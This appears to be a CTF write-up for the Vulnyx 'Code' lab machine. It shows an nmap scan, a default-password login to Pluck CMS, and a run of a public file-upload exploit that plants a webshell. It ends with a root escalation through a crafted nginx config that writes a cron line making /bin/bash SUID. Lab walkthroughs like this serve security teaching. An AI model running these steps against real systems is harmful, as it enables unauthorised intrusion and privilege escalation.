---
date: 2025-02-03T22:34:08+08:00
title : 'Vulnyx-Code'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sVC -O 192.168.1.61 -p 22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u1 (protocol 2.0)
| ssh-hostkey:
|   256 a9:a8:52:f3:cd:ec:0d:5b:5f:f3:af:5b:3c:db:76:b6 (ECDSA)
|_  256 73:f5:8e:44:0c:b9:0a:e0:e7:31:0c:04:ac:7e:ff:fd (ED25519)
80/tcp open  http    Apache httpd 2.4.57 ((Debian))
|_http-server-header: Apache/2.4.57 (Debian)
|_http-title: Apache2 Debian Default Page: It works
MAC Address: 08:00:27:55:65:63 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

点击 admin 可以登录

然后我尝试  admin 作为密码，直接登进去了

```text
$ searchsploit pluck 4.7.13
-------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                              |  Path
-------------------------------------------------------------------------------------------- ---------------------------------
Pluck CMS 4.7.13 - File Upload Remote Code Execution (Authenticated)                        | php/webapps/49909.py
-------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results

$ searchsploit -m 49909
  Exploit: Pluck CMS 4.7.13 - File Upload Remote Code Execution (Authenticated)
      URL: https://www.exploit-db.com/exploits/49909
     Path: /usr/share/exploitdb/exploits/php/webapps/49909.py
    Codes: CVE-2020-29607
 Verified: True
File Type: ASCII text, with very long lines (18078)
Copied to: /home/dingtom/49909.py

$ python3 49909.py 192.168.1.61 80 admin /pluck

Authentification was succesfull, uploading webshell

Uploaded Webshell to: http://192.168.1.61:80/pluck/files/shell.phar


www-data@code:/var/www/html/pluck/files$ sudo -l
Matching Defaults entries for www-data on code:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    use_pty

User www-data may run the following commands on code:
    (dave) NOPASSWD: /usr/bin/bash
dave@code:~$ cat user.txt
120cbafd308ec2ab24e19bbb95cb3a05

dave@code:~$ sudo -l
Matching Defaults entries for dave on code:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin,
    use_pty

User dave may run the following commands on code:
    (root) NOPASSWD: /usr/sbin/nginx

dave@code:~$ cat exploit.conf
user root;
worker_processes auto;
error_log /dev/null;
pid /dev/null;

events {}

http {
    log_format exploit '*/1 * * * * root chmod 4755 /bin/bash';
    access_log /etc/cron.d/exploit exploit;

    server {
        listen 1337;
        location / {
            return 200 "Exploit";
        }
    }
}

dave@code:~$ sudo /usr/sbin/nginx -c /home/dave/exploit.conf
$ curl http://192.168.1.61:1337
Exploit

dave@code:~$ /bin/bash -p
bash-5.2# id
uid=1000(dave) gid=1000(dave) euid=0(root) groups=1000(dave)

bash-5.2# cat .read_the_roooooooooooooot.txt
9d941d3649b0fbce0ba82c6d4dcfbb0f
```
